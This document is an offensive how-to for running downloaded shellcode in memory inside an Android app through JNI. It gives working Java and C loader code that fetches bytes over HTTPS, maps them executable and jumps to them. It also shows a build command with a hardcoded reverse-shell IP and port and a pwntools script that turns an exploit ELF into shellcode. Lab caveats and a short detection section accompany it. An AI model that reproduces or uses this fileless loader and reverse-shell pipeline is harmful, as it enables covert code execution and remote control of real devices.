# Android In-Memory Native Code Execution via JNI

## Preconditions

| Requirement | Detail |
|---|---|
| Authorized lab app | App already ships an authorized JNI native library exposing a `byte[]`-accepting native method (or you can add one to a test build) |
| Device ABI | Payload architecture must match device: `arm64-v8a` typical, `x86`/`x86_64` emulator only |
| Permissions | `<uses-permission android:name="android.permission.INTERNET" />` in manifest |
| Network policy | Cleartext HTTP blocked by default for apps targeting Android 9+; use HTTPS |
| API level | `InputStream.readAllBytes()` requires API 33+; older devices need a bounded read helper |
| Exec policy | Anonymous `PROT_EXEC` mappings may be blocked by Android version, app domain, SELinux/vendor policy, or device hardening |
| Toolchain | `musl-gcc` or aarch64 cross-compiler, `pwntools` (Python) for ELF→shellcode conversion |

## When to use

Use this pattern when you already have a native JNI bridge inside an authorized app and need to execute a native payload without dropping a second ELF to disk — e.g. a stage-2 payload generated from an ELF exploit binary, or a reverse-shell payload whose only artifact should be network traffic.

## Pattern Overview

1. Fetch raw shellcode bytes over HTTPS in Java/Kotlin.
2. Pass the byte array into a native method via JNI.
3. In native code: map RW memory → copy bytes → `mprotect` to RX → flush I-cache → call entrypoint.
4. Restore RW, wipe, and unmap.

## Java/Kotlin Side

### When to use

Bridge the download in managed code so the native layer only ever receives a byte array and never handles HTTP itself.

### Actions

1. Declare the network permission in `AndroidManifest.xml`:

   ```xml
   <uses-permission android:name="android.permission.INTERNET" />
   ```

2. Declare the native library and its entry method:

   ```java
   public final class NativeExec {
       static { System.loadLibrary("nativeexec"); }
       public static native int run(byte[] sc);
   }
   ```

3. Download and execute, off the UI thread, with a bounded read and explicit stream close:

   ```java
   byte[] sc = new java.net.URL("https://your-server/sc").openStream().readAllBytes();
   int rc = NativeExec.run(sc);
   ```

4. On API levels below 33, replace `readAllBytes()` with a bounded compatibility helper or an HTTP client that caps response size.
5. Authenticate the payload download (e.g. request signature/token) and enforce a maximum response size before invoking `run()`.
6. Run the network call on a background thread; never block the UI thread on network I/O.

## JNI Native Side (arm64/amd64)

### When to use

Perform the allocate → copy → protect → execute sequence inside the JNI method; the managed side stays payload-agnostic.

### Actions

1. Accept the payload as `jbyteArray` and read its length with `GetArrayLength`.
2. Reject zero-length input and fail out with distinct negative return codes on each error path (`-3` copy failure, `-4` `mprotect` failure).
3. Allocate anonymous writable memory sized to the payload with `mmap(NULL, len, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0)`.
4. Copy the bytes with `GetByteArrayElements` and release with `JNI_ABORT` (the native copy is authoritative).
5. Transition to RX with `mprotect(buf, len, PROT_READ|PROT_EXEC)`.
6. Clear the instruction cache before the jump — mismatched cache crashes on ARM:

   ```c
   static inline void flush_icache(void *p, size_t len) {
       __builtin___clear_cache((char*)p, (char*)p + len);
   }
   ```

7. Call the entrypoint through a function pointer and capture the return value.
8. Restore `PROT_READ|PROT_WRITE`, `memset` the buffer to zero, and `munmap` it.
9. Treat `mprotect()` failure as a hard stop condition. Do not attempt policy evasion.

Reference C skeleton:

```c
#include <jni.h>
#include <sys/mman.h>
#include <string.h>

static inline void flush_icache(void *p, size_t len) {
    __builtin___clear_cache((char*)p, (char*)p + len);
}

JNIEXPORT jint JNICALL
Java_com_example_NativeExec_run(JNIEnv *env, jclass cls, jbyteArray sc) {
    jsize len = (*env)->GetArrayLength(env, sc);
    /* ... validate len, allocate RW, obtain bytes ... */
    if (!bytes) { munmap(buf, len); return -3; }

    memcpy(buf, bytes, len);
    (*env)->ReleaseByteArrayElements(env, sc, bytes, JNI_ABORT);

    /* Make RX and execute */
    if (mprotect(buf, len, PROT_READ | PROT_EXEC) != 0) { munmap(buf, len); return -4; }
    flush_icache(buf, len);

    int (*entry)(void) = (int (*)(void))buf;
    int ret = entry();

    /* Optional: restore RW and wipe */
    mprotect(buf, len, PROT_READ | PROT_WRITE);
    memset(buf, 0, len);
    munmap(buf, len);
    return ret;
}
```

### Entrypoint contract

| Item | Decision to fix before testing |
|---|---|
| Calling convention | No arguments vs. pointer to a parameter struct |
| Position independence | Raw shellcode must be PIC; no absolute address assumptions |
| ABI | 16-byte stack alignment on arm64; preserve callee-saved registers |
| Return type | `int` if using the `int (*)(void)` function pointer type |

## ELF → Position-Independent Shellcode

### When to use

You have a working ELF exploit/payload and need it as raw bytes to feed the JNI bridge.

### Actions

1. Build a static ELF targeting the device architecture with a Linux-ABI-compatible compiler.
2. Strip symbols and link statically.
3. Convert the ELF into a self-loading shellcode blob with `pwntools` `shellcraft.loader_append`.
4. Confirm the resulting size and save it as the delivery artifact.

### Build

```bash
# amd64 emulator example; use an AArch64 cross-compiler for arm64 devices
musl-gcc -O3 -s -static -fno-pic -o exploit exploit.c \
  -DREV_SHELL_IP="\"10.10.14.2\"" -DREV_SHELL_PORT="\"4444\""
```

### Transform ELF to raw shellcode (amd64 example)

```python
# exp2sc.py
from pwn import *
context.clear(arch='amd64')
elf = ELF('./exploit')
loader = shellcraft.amd64.linux.loader_append(elf.data)
sc = asm(loader)
open('sc','wb').write(sc)
print(f"ELF size={len(elf.data)}, shellcode size={len(sc)}")
```

### Why loader_append works

It emits architecture-specific loader shellcode followed by the embedded ELF, maps the program's segments, and transfers control to its entry point. This does **not** make an arbitrary ELF Android-compatible: architecture, system-call ABI, static vs. dynamic linking, relocations, and the process security policy must all match.

## Delivery

### When to use

Stage the shellcode so it is only ever in memory and only reachable by the authorized app.

### Actions

1. Host the `sc` file on an authenticated HTTPS server you control.
2. Confirm cleartext is not required — Android 9+ blocks it by default; add a network security config only if you must relax it.
3. Have the lab app download `sc` and invoke the JNI bridge.
4. Listen on your operator host for the reverse connection the payload establishes.
5. Verify the endpoint only after the JNI call returns or the connection lands.

## Validation Workflow for Kernel Payloads

### When to use

When the payload targets the kernel rather than userland, offsets and mitigations differ per build.

### Actions

1. Obtain a symbolized `vmlinux` for the exact target build for fast offset recovery.
2. Prototype primitives on a convenient debug image when available.
3. Always re-validate on the real Android target: kallsyms, KASLR slide, page-table layout, and mitigation state all differ.
4. Re-derive offsets after every device or ROM change.

## Hardening / Detection (Blue Team)

### When to use

Deploy or assess controls in an app domain that allows native execution.

### Actions

1. Disallow anonymous `PROT_EXEC` mappings in app domains where SELinux policy allows the restriction.
2. Enforce strict code integrity: no dynamic native loading from network, and validate update channels.
3. Monitor for the behavioral signature: network retrieval → large `byte[]` copy → anonymous `mmap`/`mprotect` RW→RX transition → jump.
4. Alert on `mprotect` to `PROT_EXEC` from anonymous mappings and on preceding bulk byte-array copies.

## Pitfalls

| Symptom | Cause / fix |
|---|---|
| `mprotect` fails | Exec-mem policy, SELinux, or device hardening — stop, do not evade |
| Crash on ARM after jump | Stale instruction cache — call `__builtin___clear_cache` |
| Wrong architecture crash | Payload arch ≠ device ABI; x86 only on emulators |
| `readAllBytes` unresolved | API < 33 — use bounded helper or HTTP client |
| No connection to listener | Check app has INTERNET permission, cleartext blocked, payload ABI mismatch |
